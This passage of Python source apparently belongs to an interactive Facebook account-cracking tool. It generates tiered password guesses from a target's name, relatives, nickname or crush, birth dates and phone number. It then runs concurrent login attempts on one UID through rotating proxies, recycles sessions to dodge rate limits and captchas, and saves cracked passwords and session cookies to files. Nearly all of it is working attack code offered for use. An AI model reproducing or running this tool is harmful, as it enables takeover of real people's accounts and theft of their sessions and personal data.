        "dob_tokens": dob_tokens, "dob_sep_tokens": dob_sep_tokens,
        "phone_tokens": ptoks, "phone_intl": pintl, "age_tokens": age_tokens,
        "today_year": today.year,
    }


def build_master_candidates(d, cap=HACKER_CAP):
    """Build the full ordered candidate list (highest probability first).

    BASIC  = master[:5000]
    SMART  = master[:50000]
    HACKER = master (capped at `cap`)
    Every candidate is 6..14 characters long, unique, and built only from the
    profile data (never from the UID).
    """
    out = []
    seen = set()

    def add(c):
        if len(out) >= cap:
            return
        if MIN_PASSWORD_LEN <= len(c) <= MAX_PASSWORD_LEN and c not in seen:
            seen.add(c)
            out.append(c)

    def full():
        return len(out) >= cap

    words = d["words"]
    first, last = d["first"], d["last"]
    dob = d["dob_tokens"]
    ptoks = d["phone_tokens"]
    cur_year = d["today_year"]

    cases = []                                # lower + Capitalised per word
    for w in words:
        cases.append(w)
        cw = w.capitalize()
        if cw != w:
            cases.append(cw)

    # ---- 1. plain identity + name joins -------------------------------- #
    for w in words:
        add(w)
        add(w.capitalize())
    if first and last:
        F, L = first.capitalize(), last.capitalize()
        for c in (F + L, L + F, F + "_" + L, L + "_" + F,
                  first + "_" + last, last + "_" + first,
                  F + "." + L, first + "." + last, F + "-" + L,
                  first + "-" + last, first + " " + last, F + " " + L,
                  first[0] + last, first[0] + "_" + last, first[0] + "." + last,
                  last + first[0], first + last[0], first + "_" + last[0],
                  first + "." + last[0], last + "_" + first[0],
                  last + "." + first[0], last[0] + "_" + first):
            add(c)
    for w in words[:2]:
        add(w.upper())
    # own first name + family/extra name with a separator (aakash_ram, ram.aakash)
    if first:
        for toks in (d["family"][:6] + d["extras"][:6]):
            t = toks[0]
            if t == first:
                continue
            for sep in ("_", ".", "-"):
                add(first + sep + t)
                add(t + sep + first)
                add(first.capitalize() + sep + t.capitalize())
    if full():
        return out

    # ---- 2. base + top numeric suffixes -------------------------------- #
    for v in cases:
        for n in TOP_NUMS:
            add(v + n)
    if full():
        return out

    # ---- 3. base + top symbol suffixes / symbol prefixes ---------------- #
    for v in cases:
        for s in TOP_SYMS:
            add(v + s)
    for v in cases:
        for s in ("@", "!", "#", "_", ".", "$"):
            add(s + v)
    if full():
        return out

    # ---- 4. base + DOB tokens (AD + BS) -------------------------------- #
    for v in cases:
        for t in dob:
            add(v + t)
    if full():
        return out

    # ---- 5. base + phone digits ---------------------------------------- #
    for v in cases:
        for t in ptoks:
            add(v + t)
    if full():
        return out

    # ---- 6. standalone DOB / phone / year numbers ----------------------- #
    for t in dob:
        add(t)
    for t in ptoks:
        add(t)
    for t in d["phone_intl"]:
        add(t)
    for y in range(1970, cur_year + 1):
        add(str(y))
    if full():
        return out

    # ---- 7. Nepali flavour + global top-300 common passwords ------------ #
    for w in NEPAL_COMMON:
        add(w)
    for w in COMMON_PASSWORDS[:300]:
        add(w)
    if full():
        return out

    # ---------------------------- SMART starts here --------------------- #

    # ---- 8. base + 00..99 ----------------------------------------------- #
    nums2 = []
    for n in range(100):
        nums2.append(str(n))
        if n < 10:
            nums2.append("%02d" % n)
    for v in cases:
        for n in nums2:
            add(v + n)
    if full():
        return out

    # ---- 9. prefix number / 0..99 + base -------------------------------- #
    for v in cases:
        for n in TOP_NUMS[:30]:
            add(n + v)
    for v in cases:
        for n in range(100):
            add(str(n) + v)
    if full():
        return out

    # ---- 10. base + year (1970..now) / birth-year + base ----------------- #
    years = [str(y) for y in range(1970, cur_year + 1)]
    for v in cases:
        for y in years:
            add(v + y)
    dob_years = [str(x[0]) for x in (d["dob_ad"], d["dob_bs"]) if x]
    for v in cases:
        for y in dob_years:
            add(y + v)
            for s in ("@", "!", "#", "_"):
                add(y + s + v)
    if full():
        return out

    # ---- 11. base + year + symbol ---------------------------------------- #
    for v in cases:
        for y in years:
            for s in ("!", "@", "#"):
                add(v + y + s)
                add(v + s + y)
            for s in (".", "_"):
                add(v + s + y)
    if full():
        return out

    # ---- 12. symbol + base + top number ---------------------------------- #
    for v in cases:
        for s in ("@", "!", "#"):
            for n in TOP_NUMS[:20]:
                add(s + v + n)
    if full():
        return out

    # ---- 13. base + DOB token + symbol ----------------------------------- #
    for v in cases:
        for t in dob[:12]:
            for s in ("!", "@", "#"):
                add(v + t + s)
                add(v + s + t)
    if full():
        return out

    # ---- 14. age guesses -------------------------------------------------- #
    for a in d["age_tokens"]:
        add(a)
        for v in cases[:8]:
            add(v + a)
            add(a + v)
    if full():
        return out

    # ---- 15. base + relation / love words -------------------------------- #
    for v in cases:
        for a in AFFIX_WORDS:
            add(v + a)
            add(v + a.capitalize())
            add(a + v)
        for p in NAME_PREFIXES:
            add(p + v)
            add(p + "_" + v)
    if full():
        return out

    # ---- 16. leet "h4ck3r" spellings -------------------------------------- #
    leet_cases = []
    for w in words[:10]:
        for lw in leet_forms(w):
            if lw not in leet_cases:
                leet_cases.append(lw)
    for v in leet_cases:
        add(v)
        for n in TOP_NUMS[:20]:
            add(v + n)
        for s in TOP_SYMS[:10]:
            add(v + s)
    if full():
        return out

    # ---- 17. UPPER case forms ---------------------------------------------- #
    upper_cases = []
    for w in words:
        u = w.upper()
        if u != w and u != w.capitalize() and u not in upper_cases:
            upper_cases.append(u)
    for v in upper_cases:
        add(v)
        for n in TOP_NUMS[:20]:
            add(v + n)
    if full():
        return out

    # ---- 18. CamelCase joins + numbers / symbols ---------------------------- #
    if first and last:
        for v in (first.capitalize() + last.capitalize(),
                  last.capitalize() + first.capitalize()):
            for n in TOP_NUMS[:20]:
                add(v + n)
            for s in TOP_SYMS[:10]:
                add(v + s)
    if full():
        return out

    # ---- 19. remaining global common passwords ------------------------------ #
    for w in COMMON_PASSWORDS[300:]:
        add(w)
    if full():
        return out

    # ---- 20. base + 100..999 (plain) + zero-padded 000..099 ----------------- #
    for v in cases:
        for n in range(100, 1000):
            add(v + str(n))
    for v in cases:
        for n in range(100):
            add(v + "%03d" % n)
    if full():
        return out

    # ---------------------------- HACKER starts here -------------------- #

    # ---- 21. leet / UPPER forms + 000..999 ---------------------------------- #
    for v in leet_cases:
        for n in range(1000):
            add(v + str(n))
    for v in upper_cases[:12]:
        for n in range(1000):
            add(v + str(n))
    if full():
        return out

    # ---- 22. base + 1000..9999 ---------------------------------------------- #
    for v in cases:
        for n in range(1000, 10000):
            add(v + str(n))
    if full():
        return out

    # ---- 23. base + number + symbol (0..999) -------------------------------- #
    for v in cases:
        for n in range(1000):
            for s in ("!", "@", "#", "."):
                add(v + str(n) + s)
    if full():
        return out

    # ---- 24. symbol + base + number (0..999) -------------------------------- #
    for v in cases:
        for s in ("@", "!", "#"):
            for n in range(1000):
                add(s + v + str(n))
    if full():
        return out

    # ---- 25. number (100..999) + base ---------------------------------------- #
    for v in cases:
        for n in range(100, 1000):
            add(str(n) + v)
    if full():
        return out

    # ---- 26. base + year + more symbols -------------------------------------- #
    for v in cases:
        for y in years:
            for s in (".", "_", "$", "1"):
                add(v + y + s)
    if full():
        return out

    # ---- 27. separator DOB forms (standalone + with base) -------------------- #
    for t in d["dob_sep_tokens"]:
        add(t)
    for v in cases:
        for t in d["dob_sep_tokens"]:
            add(v + t)
            for s in ("!", "@"):
                add(v + t + s)
    if full():
        return out

    # ---- 28. prefix word + base + 0..99 -------------------------------------- #
    for v in cases:
        for p in NAME_PREFIXES:
            for n in range(100):
                add(p + v + str(n))
    if full():
        return out

    # ---- 29. doubles / separator joins + numbers ------------------------------ #
    for w in words[:4]:
        add(w + w)
    if first and last:
        for v in (first + "_" + last, last + "_" + first,
                  first + "." + last, first + "-" + last):
            for n in TOP_NUMS[:20]:
                add(v + n)
    return out


def tier_sizes(master):
    return {
        "BASIC": min(BASIC_SIZE, len(master)),
        "SMART": min(SMART_SIZE, len(master)),
        "HACKER": len(master),
    }


# =========================================================================== #
# 3. Single-target concurrent runner                                          #
# =========================================================================== #

GREEN = fb.GREEN
RED = fb.RED
WHITE = fb.WHITE
YELLOW = fb.YELLOW
BLUE = fb.BLUE
ORANGE = fb.ORANGE
N = fb.N

PRINT_LOCK = fb.PRINT_LOCK
STATUS_CB = None


def progress_path():
    return os.path.join(fb.out_dir(), "fb_single_progress.json")


def log(msg):
    fb.log(msg)


def banner(lines):
    fb.banner(lines)


def linex():
    fb.linex()


def animation(txt):
    fb.animation(txt)


def ask(prompt):
    return fb.ask(prompt)


def choose(prompt=" CHOOSE : "):
    return ask("%s%s%s" % (BLUE, prompt, WHITE)).strip()


def ask_int(prompt, default=None, minimum=1, maximum=None):
    while True:
        raw = ask("%s%s%s" % (BLUE, prompt, WHITE)).strip()
        if not raw and default is not None:
            return default
        if raw.isdigit():
            v = int(raw)
            if v >= minimum and (maximum is None or v <= maximum):
                return v
        hi = (" and <= %d" % maximum) if maximum is not None else ""
        print("    %s! enter a whole number >= %d%s%s" % (RED, minimum, hi, N))


class SingleRunner:
    """Shared state for N workers that all test the SAME UID.

    Workers pull the next untried password from one shared cursor, so every
    worker tries a different candidate at the same time. Rate-limit cooldowns
    are shared; the candidate that hit the limit is put back for retry.
    """

    def __init__(self, args, uid, candidates, start_index, pool,
                 cookie_file, checkpoint_file):
        self.args = args
        self.uid = uid
        self.candidates = candidates
        self.total = max(0, len(candidates) - start_index)
        self.pool = pool
        self.cookie_path = cookie_file
        self.checkpoint_path = checkpoint_file
        self.lock = threading.RLock()
        self.file_lock = threading.Lock()
        self.stop = threading.Event()
        self.next_index = start_index
        self.retry = collections.deque()      # (index, password) to try again
        self.unconsumed = set()               # indices handed out, not finished
        self.in_flight = 0
        self.attempts = 0                     # completed checks
        self.blocks = 0
        self.captchas = 0
        self.unknowns = 0
        self.cooldown_until = 0.0
        self.stop_reason = None
        self.accepting = True                 # first hit claims the result
        self.hits = []
        self.ok = 0
        self.cp = 0
        self.ready_workers = 0
        self.start = time.time()
        self._last_save = 0.0

    # ---- shared candidate cursor ----
    def take(self):
        with self.lock:
            if self.stop.is_set():
                return None
            if self.retry:
                idx, pwd = self.retry.popleft()
                self.in_flight += 1
                return idx, pwd
            if self.next_index >= len(self.candidates):
                return None
            idx = self.next_index
            self.next_index += 1
            self.unconsumed.add(idx)
            self.in_flight += 1
            return idx, self.candidates[idx]

    def finish(self, idx, requeue=False, counted=True):
        with self.lock:
            self.in_flight -= 1
            if requeue:
                self.retry.appendleft((idx, self.candidates[idx]))
            else:
                self.unconsumed.discard(idx)
            if counted:
                self.attempts += 1

    def all_done(self):
        with self.lock:
            return ((not self.retry) and self.in_flight == 0
                    and self.next_index >= len(self.candidates))

    def snapshot_status(self):
        with self.lock:
            return {"done": self.attempts, "total": self.total,
                    "ok": self.ok, "cp": self.cp,
                    "blocks": self.blocks, "captchas": self.captchas,
                    "unknowns": self.unknowns}

    # ---- resume support ----
    def resume_index(self):
        with self.lock:
            idx = self.next_index
            if self.unconsumed:
                idx = min(idx, min(self.unconsumed))
            return idx

    def save_progress(self, force=False):
        now = time.time()
        if not force and now - self._last_save < 2.0:
            return
        self._last_save = now
        data = {
            "uid": self.uid,
            "mode": getattr(self.args, "mode_name", ""),
            "total": len(self.candidates),
            "next": self.resume_index(),
            "updated": datetime.datetime.now().isoformat(timespec="seconds"),
        }
        try:
            with self.file_lock:
                tmp = progress_path() + ".tmp"
                with open(tmp, "w", encoding="utf-8") as f:
                    json.dump(data, f)
                os.replace(tmp, progress_path())
        except OSError:
            pass

    # ---- result recording (same files / format as fb_brute_pc.py) ----
    def record_hit(self, password, status, sess, engine, wid):
        snap = fb.cookies_snapshot(sess)
        cheader = "; ".join("%s=%s" % kv for kv in snap.items())
        name = fb.fetch_profile_name(sess)
        hit = {"uid": self.uid, "password": password, "status": status,
               "name": name, "cookies": snap, "cookie_header": cheader,
               "engine": engine, "worker": wid,
               "saved_at": datetime.datetime.now().isoformat(timespec="seconds")}
        with self.lock:
            self.hits.append(hit)
            if status == "CHECKPOINT":
                self.cp += 1
            else:
                self.ok += 1

        # SUCCESS  -> cookie.txt      : uid|password|cookie
        # CHECKPOINT (2FA) -> checkpoint.txt : uid|password
        if status == "CHECKPOINT":
            out_path = self.checkpoint_path
            line = "%s|%s" % (self.uid, password)
        else:
            out_path = self.cookie_path
            line = "%s|%s|%s" % (self.uid, password, cheader)
        try:
            with self.file_lock:
                with open(out_path, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
        except OSError as e:
            log("[!] could not write %s: %s" % (out_path, e))

        tag = "CP" if status == "CHECKPOINT" else "OK"
        banner([
            "  [%s] %s  |  %s" % (tag, self.uid, name or "?"),
            "  Password : %s" % password,
            "  Username : %s" % (name or "?"),
            "  UID      : %s" % snap.get("c_user", "?"),
            "  Cookies  : %s" % cheader,
            "  Saved    : %s" % out_path,
        ])


def draw_status(runner):
    """Live progress line (thread safe, < 110 chars so fb.log can wipe it)."""
    cb = STATUS_CB
    if cb is not None and cb is not draw_status:
        try:
            cb(runner)
            return
        except Exception:
            pass
    s = runner.snapshot_status()
    pct = (s["done"] / s["total"] * 100.0) if s["total"] else 0.0
    elapsed = max(1e-9, time.time() - runner.start)
    rate = s["done"] / elapsed
    left = max(0, s["total"] - s["done"])
    eta = left / rate if rate > 0 else 0.0
    if eta < 86400:
        eta_txt = time.strftime("%H:%M:%S", time.gmtime(eta))
    else:
        eta_txt = "%.1fd" % (eta / 86400.0)
    with PRINT_LOCK:
        line = ("\r{WHITE}[{GREEN}FB{WHITE}] {WHITE}{done}/{total}{WHITE}  "
                "{WHITE}OK[{GREEN}{ok}{WHITE}]{WHITE} CP[{GREEN}{cp}{WHITE}]{WHITE} "
                "{GREEN}{pct:3.0f}%{WHITE} {GREEN}{rate:.1f}/s{WHITE} "
                "ETA {eta} BLK[{blocks}] CAP[{captchas}]{N}   ").format(
            WHITE=WHITE, GREEN=GREEN, N=N, done=s["done"], total=s["total"],
            ok=s["ok"], cp=s["cp"], pct=pct, rate=rate, eta=eta_txt,
            blocks=s["blocks"], captchas=s["captchas"])
        sys.stdout.write(line)
        sys.stdout.flush()


def single_worker(wid, runner):
    args = runner.args
    proxy = runner.pool.acquire() if runner.pool else None
    sess = desc = cached = None
    attempts_here = 0

    def recycle(new_proxy_too=True):
        nonlocal proxy, sess, desc, cached, attempts_here
        if new_proxy_too and runner.pool:
            proxy = runner.pool.acquire()
        sess, desc, cached = fb.establish_session(args.engine, proxy, args.lang)
        attempts_here = 0

    def ensure_session():
        nonlocal proxy
        wait = 0
        for _try in range(10):
            if runner.stop.is_set():
                return False
            try:
                recycle(new_proxy_too=False)
                return True
            except Exception as e:
                if runner.pool:
                    runner.pool.mark_bad(proxy)
                    proxy = runner.pool.acquire()
                wait = min(wait + 3, 30)
                log("[w%d] session setup failed (%s) - retrying in %ds" %
                    (wid, str(e)[:90], wait))
                runner.stop.wait(wait)
        log("[w%d] giving up on this worker (no usable session/proxy)" % wid)
        return False

    if not ensure_session():
        return
    with runner.lock:
        runner.ready_workers += 1
    log("[w%d] ready (%s, %s)" % (wid, desc, proxy or "direct"))

    while not runner.stop.is_set():
        # shared rate-limit cooldown: every worker waits together
        while not runner.stop.is_set():
            with runner.lock:
                left = runner.cooldown_until - time.time()
            if left <= 0:
                break
            runner.stop.wait(min(left, 0.25))
        if runner.stop.is_set():
            break

        item = runner.take()
        if item is None:
            if runner.all_done():
                return
            runner.stop.wait(0.1)
            continue
        idx, pwd = item

        if sess is None and not ensure_session():
            runner.finish(idx, requeue=True, counted=False)
            return

        try:
            status, reason, r, cached = fb.attempt_login(
                sess, runner.uid, pwd, cached,
                key_max_age=getattr(args, "key_max_age", None),
                flow=getattr(args, "flow", None))
        except KeyboardInterrupt:
            runner.finish(idx, requeue=True, counted=False)
            return
        except Exception as e:
            log("[w%d] '%s' on %s failed (%s) - rotating session/proxy" %
                (wid, pwd, runner.uid, e))
            if runner.pool:
                runner.pool.mark_bad(proxy)
            try:
                recycle()
            except Exception:
                sess = None
            runner.finish(idx, requeue=True, counted=False)
            runner.stop.wait(2)
            continue

        draw_status(runner)

        # ---------------- classify the answer ---------------- #
        if status in ("SUCCESS", "CHECKPOINT"):
            claim = False
            with runner.lock:
                if runner.accepting:
                    runner.accepting = False
                    claim = True
                    runner.stop_reason = status
                runner.attempts += 1
                runner.unconsumed.discard(idx)
                runner.in_flight -= 1
            runner.stop.set()
            if claim:
                runner.record_hit(pwd, status, sess, desc, wid)

        elif status == "WRONG":
            runner.finish(idx, counted=True)

        elif status in ("BLOCKED", "CAPTCHA"):
            wait = 0.0
            n = 0
            ended = False
            with runner.lock:
                now = time.time()
                in_cool = now < runner.cooldown_until
                runner.retry.appendleft((idx, pwd))      # not verified -> retry
                runner.in_flight -= 1
                if not in_cool:
                    if status == "BLOCKED":
                        runner.blocks += 1
                        n = runner.blocks
                        wait = min(args.block_wait * (1.6 ** (n - 1)), 1800.0)
                    else:
                        runner.captchas += 1
                        n = runner.captchas
                        wait = min(args.block_wait, 240.0)
                    runner.cooldown_until = max(runner.cooldown_until, now + wait)
                    if n >= args.per_target_blocks:
                        ended = True
                        runner.stop_reason = status
            if ended:
                runner.stop.set()
                log("[w%d] [!] %s x%d - giving up on this UID (raise BLOCK LIMIT "
                    "or use proxies)" % (wid, status, n))
            elif not in_cool:
                log("[w%d] [!] %s (%s) - all workers cooling %.0fs, will retry '%s'" %
                    (wid, status, reason, wait, pwd))
            else:
                log("[w%d] [!] %s during cooldown - waiting, will retry '%s'" %
                    (wid, status, pwd))

        elif status == "NO_ACCOUNT":
            runner.finish(idx, counted=True)
            with runner.lock:
                runner.stop_reason = "no_account"
            runner.stop.set()
            log("[x] %s: identifier not connected to any account - stopping" % runner.uid)

        elif status == "DISABLED":
            runner.finish(idx, counted=True)
            with runner.lock:
                runner.stop_reason = "disabled"
            runner.stop.set()
            log("[x] %s: account disabled/locked - stopping" % runner.uid)

        else:                                            # UNKNOWN
            runner.finish(idx, counted=True)
            with runner.lock:
                runner.unknowns += 1
            log("[w%d] [?] %s '%s' -> %s" % (wid, runner.uid, pwd, reason))

        runner.save_progress(force=False)

        # recycle this worker's session regularly (fresh datr / new proxy)
        attempts_here += 1
        if attempts_here >= args.recycle_every:
            try:
                recycle()
            except Exception:
                sess = None
                attempts_here = 0

        if not runner.stop.is_set():
            runner.stop.wait(random.uniform(args.min_delay, args.max_delay))


def execute_run(cfg, uid, candidates, start_index, pool, cookie_file,
                checkpoint_file, status_cb=None):
    """Spawn the worker pool over one candidate list, join, summarise."""
    global STATUS_CB
    STATUS_CB = status_cb
    runner = SingleRunner(cfg, uid, candidates, start_index, pool,
                          cookie_file, checkpoint_file)

    key_line = fb.preflight_key_check(cfg, pool)

    mode_name = getattr(cfg, "mode_name", "CUSTOM")
    banner([
        "  Starting single-UID check",
        "  Target UID  : %s   (login identifier only)" % uid,
        "  Mode        : %s   (%d combinations)" % (mode_name, runner.total),
        "  Workers     : %d (%s) - each tries a different password at once" %
        (cfg.threads, "proxies" if pool else "direct connection"),
        "  Resume from : #%d" % start_index if start_index else
        "  Start at    : #0",
        "  Accepted    : %s   (uid|password|cookie)" % cookie_file,
        "  2FA/checkpt : %s   (uid|password)" % checkpoint_file,
        "  Press Ctrl+C to stop anytime - progress is saved for resume.",
    ] + ([key_line] if key_line else []))

    runner.start = time.time()
    threads = []
    for wid in range(cfg.threads):
        t = threading.Thread(target=single_worker, args=(wid, runner), daemon=True)
        t.start()
        threads.append(t)
        time.sleep(0.15)                       # stagger worker start

    try:
        while any(t.is_alive() for t in threads):
            time.sleep(0.3)
    except KeyboardInterrupt:
        print()
        log("[!] stopped by user (Ctrl+C) - shutting down workers...")
        runner.stop.set()
        for t in threads:
            t.join(timeout=3)

    runner.save_progress(force=True)

    elapsed = max(1e-9, time.time() - runner.start)
    mins = elapsed / 60.0
    rate = runner.attempts / elapsed
    tried = runner.attempts
    resume_at = runner.resume_index()

    if runner.hits:
        h = runner.hits[0]
        result_line = "FOUND [%s]  password = %s" % (
            "CP" if h["status"] == "CHECKPOINT" else "OK", h["password"])
    elif runner.stop_reason in ("BLOCKED", "CAPTCHA"):
        result_line = "STOPPED (%s) - resume later / raise BLOCK LIMIT / use proxies" % runner.stop_reason
    elif runner.stop_reason == "no_account":
        result_line = "UID is not connected to any account"
    elif runner.stop_reason == "disabled":
        result_line = "account disabled / locked"
    elif resume_at >= len(candidates):
        result_line = "NOT FOUND - all %d combinations were tried" % runner.total
    else:
        result_line = "STOPPED - %d/%d tried (progress saved for resume)" % (tried, runner.total)

    banner([
        "  FINISHED in %.1f min  (%.1f checks/sec, %d checks)" % (mins, rate, tried),
        "  Result      : %s" % result_line,
        "  Tried       : %d / %d  (next resume point: #%d)" % (tried, runner.total, resume_at),
        "  ACCEPTED    : %d   ->  %s   (uid|password|cookie)" % (runner.ok, cookie_file),
        "  2FA/CHKPT   : %d   ->  %s   (uid|password)" % (runner.cp, checkpoint_file),
        "  Rate limits : block x%d, captcha x%d, unknown x%d" %
        (runner.blocks, runner.captchas, runner.unknowns),
        "  Workers ok  : %d / %d" % (runner.ready_workers, cfg.threads),
    ])
    if runner.ready_workers == 0:
        log("[!] no worker could connect - check your proxies/network.")
    return runner


# =========================================================================== #
# 4. Interactive interface (same colours / style as fb_brute_pc.py)           #
# =========================================================================== #

def ask_proxy():
    """Single proxy URL or a file with one proxy per line."""
    while True:
        raw = ask("%s<%s~~%s>%s PROXY URL OR FILE (Enter = direct) : %s" %
                  (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip().strip('"').strip("'")
        if not raw:
            print("%s    ok - direct connection%s" % (YELLOW, N))
            return None
        if os.path.isfile(raw):
            with open(raw, "r", encoding="utf-8-sig", errors="replace") as f:
                proxies = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
            pool = fb.ProxyPool(proxies)
            if pool:
                print("%s    ok - %d proxies loaded%s" % (GREEN, len(pool.items), N))
                return pool
            print("%s    ! that file had no proxies - try again%s" % (RED, N))
        elif "://" in raw or re.match(r"^[\w\-.]+:\d+$", raw):
            return fb.ProxyPool([raw])
        else:
            print("%s    ! not an existing file or a proxy URL - try again%s" % (RED, N))


def load_progress():
    try:
        with open(progress_path(), "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return None


def clear_progress():
    try:
        os.remove(progress_path())
    except OSError:
        pass


def ask_dob_ad():
    while True:
        raw = ask("%s<%s~~%s>%s DATE OF BIRTH - AD  (e.g. 2003-05-15 or 15/05/2003, Enter = skip) : %s" %
                  (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
        if not raw:
            return None
        parsed = parse_ad_date(raw)
        if parsed:
            return parsed
        print("%s    ! could not read that AD date - try 2003-05-15 / 15-05-2003 / 15 may 2003%s" %
              (RED, N))


def ask_dob_bs():
    while True:
        raw = ask("%s<%s~~%s>%s DATE OF BIRTH - BS / Bikram Sambat (BC)  (e.g. 2060-02-01, Enter = skip) : %s" %
                  (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
        if not raw:
            return None
        parsed = parse_bs_date(raw)
        if parsed:
            return parsed
        print("%s    ! could not read that BS date (use YYYY-MM-DD, e.g. 2060-02-01)%s" %
              (RED, N))


def crack_single():
    fb.clear_screen()
    fb.banner_logo()
    fb.info()
    linex()

    # ---------------- target information ---------------- #
    uid = ""
    while not uid:
        uid = ask("%s<%s~~%s>%s FACEBOOK UID (used only to sign in, never in passwords) : %s" %
                  (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
        if not uid:
            print("%s    ! UID is required%s" % (RED, N))

    first = ""
    while not ascii_tokens(first):
        first = ask("%s<%s~~%s>%s FIRST NAME : %s" %
                    (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
        if not ascii_tokens(first):
            print("%s    ! enter a valid first name (letters)%s" % (RED, N))

    last = ask("%s<%s~~%s>%s LAST NAME (Enter = skip) : %s" %
               (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()

    nfam = ask_int("%s<%s~~%s>%s HOW MANY FAMILY / RELATIVE NAMES DO YOU WANT TO GIVE (0 = none) : %s" %
                   (ORANGE, GREEN, ORANGE, BLUE, WHITE), default=0, minimum=0, maximum=40)
    family = []
    for i in range(nfam):
        nm = ask("%s    FAMILY / RELATIVE %d/%d (full or first name, Enter = skip) : %s" %
                 (BLUE, i + 1, nfam, WHITE)).strip()
        if nm:
            family.append(nm)

    raw_extra = ask("%s<%s~~%s>%s EXTRA WORDS - nickname, crush, village, college... (comma separated, Enter = skip) : %s" %
                    (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()
    extras = [p.strip() for p in re.split(r"[,;]", raw_extra) if p.strip()]

    ad = ask_dob_ad()
    bs = ask_dob_bs()

    # ---------------- AD <-> BS conversion ---------------- #
    derived_bs = derived_ad = None
    if ad:
        derived_bs = ad_to_bs(datetime.date(*ad))
        if derived_bs is None:
            print("%s    ! AD date is outside the BS table - BS side skipped%s" % (YELLOW, N))
    if bs:
        d = bs_to_ad(*bs)
        if d is None:
            print("%s    ! BS date is invalid - ignored%s" % (RED, N))
            bs = None
        else:
            derived_ad = (d.year, d.month, d.day)
    if ad and not bs:
        bs = derived_bs
    elif bs and not ad:
        ad = derived_ad
    elif ad and bs and derived_bs and derived_ad:
        if abs((datetime.date(*ad) - datetime.date(*derived_ad)).days) > 3:
            print("%s    ! note: your AD and BS dates do not look like the same day - "
                  "BOTH will be used anyway%s" % (YELLOW, N))

    phone = ask("%s<%s~~%s>%s PHONE NUMBER (Enter = skip) : %s" %
                (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip()

    # ---------------- build combinations ---------------- #
    linex()
    print("%s[%s*%s]%s generating smart combinations (no UID inside any password) ..." %
          (WHITE, GREEN, WHITE, WHITE))
    data = prepare_profile(first, last, family, ad, bs, phone, extras)
    master = build_master_candidates(data)
    if not master:
        print("%s[×] no usable combinations - add more info%s" % (RED, N))
        ask("%s Press enter to back " % WHITE)
        return
    sizes = tier_sizes(master)

    linex()
    print("%s<%s~~%s>%s UID (login only) : %s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, uid))
    print("%s<%s~~%s>%s NAME WORDS       : %s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN,
                                                     ", ".join(data["words"][:14]) + (" ..." if len(data["words"]) > 14 else "")))
    if ad:
        d = datetime.date(*ad)
        print("%s<%s~~%s>%s DOB AD           : %s%s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, d.isoformat(), N))
    if bs:
        d = bs_to_ad(*bs)
        print("%s<%s~~%s>%s DOB BS           : %s%04d-%02d-%02d%s  (= AD %s)" %
              (ORANGE, GREEN, ORANGE, BLUE, GREEN, bs[0], bs[1], bs[2], N, d.isoformat() if d else "?"))
    if data["phone_tokens"]:
        print("%s<%s~~%s>%s PHONE TOKENS     : %s%s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN,
                                                           ", ".join(data["phone_tokens"]), N))
    print("%s<%s~~%s>%s COMBINATIONS     : %sbasic %d | smart %d | hacker %d%s" %
          (ORANGE, GREEN, ORANGE, BLUE, WHITE, sizes["BASIC"], sizes["SMART"], sizes["HACKER"], N))

    # ---------------- tier menu ---------------- #
    linex()
    print("%s<%s1%s> %sBASIC   (1k-5k)   %s: %s%d combinations%s  - highest probability first" %
          (ORANGE, GREEN, ORANGE, BLUE, YELLOW, GREEN, sizes["BASIC"], N))
    print("%s<%s2%s> %sSMART   (10k-50k) %s: %s%d combinations%s  - adds dates, prefixes, leet, affixes" %
          (ORANGE, GREEN, ORANGE, BLUE, YELLOW, GREEN, sizes["SMART"], N))
    print("%s<%s3%s> %sHACKER  (all <15) %s: %s%d combinations%s  - every plausible structured combo" %
          (ORANGE, GREEN, ORANGE, BLUE, YELLOW, GREEN, sizes["HACKER"], N))
    linex()
    mode_name = None
    limit = 0
    while mode_name is None:
        raw = choose(" CHOOSE MODE : ")
        if raw in ("1", "2", "3"):
            mode_name, limit = {"1": ("BASIC", sizes["BASIC"]),
                                "2": ("SMART", sizes["SMART"]),
                                "3": ("HACKER", sizes["HACKER"])}[raw]
        else:
            print("%s    ! choose 1, 2 or 3%s" % (RED, N))
    cands = master[:limit]
    del master
    print("%s[%s•%s]%s %s - first 12: %s%s" %
          (WHITE, GREEN, WHITE, WHITE, mode_name, ", ".join(cands[:12]), N))

    # ---------------- proxy ---------------- #
    linex()
    use_proxy = choose("DO YOU WANT TO USE PROXY (y/n) : ").lower().startswith("y")
    if use_proxy:
        linex()
        print("%s<%s1%s> %sSINGLE PROXY URL   %s(http / socks5 / user:pass ok)" %
              (ORANGE, GREEN, ORANGE, BLUE, YELLOW))
        print("%s<%s2%s> %sPROXY FILE        %s(one proxy per line)" %
              (ORANGE, GREEN, ORANGE, BLUE, YELLOW))
        linex()
        pool = ask_proxy()
    else:
        pool = None
        print("%s    ok - direct connection (your own IP)%s" % (YELLOW, N))

    # ---------------- workers / block limit ---------------- #
    linex()
    dflt = 12 if pool else 3
    threads = ask_int("TOTAL WORKERS (try this many passwords at once) : ",
                      default=dflt, minimum=1, maximum=100)
    if not pool and threads > 3:
        print("%s    ! %d workers without proxies share YOUR IP - Facebook rate-limits fast%s" %
              (YELLOW, threads, N))
    blocks = ask_int("BLOCK LIMIT : ", default=2, minimum=1)
    linex()
    show_cookie = choose("DO YOU WANT TO SHOW COOKIE (y/n) : ").lower().startswith("y")

    # ---------------- resume? ---------------- #
    start_index = 0
    st = load_progress()
    if (st and st.get("uid") == uid and st.get("mode") == mode_name
            and st.get("total") == len(cands)):
        nxt = int(st.get("next", 0) or 0)
        if 0 < nxt < len(cands):
            linex()
            ans = choose("RESUME PREVIOUS RUN from check #%d / %d ? (y/n) : " %
                         (nxt, len(cands))).lower()
            if ans.startswith("y"):
                start_index = nxt
                print("%s    ok - resuming at #%d (%d left)%s" %
                      (GREEN, start_index, len(cands) - start_index, N))

    # ---------------- run ---------------- #
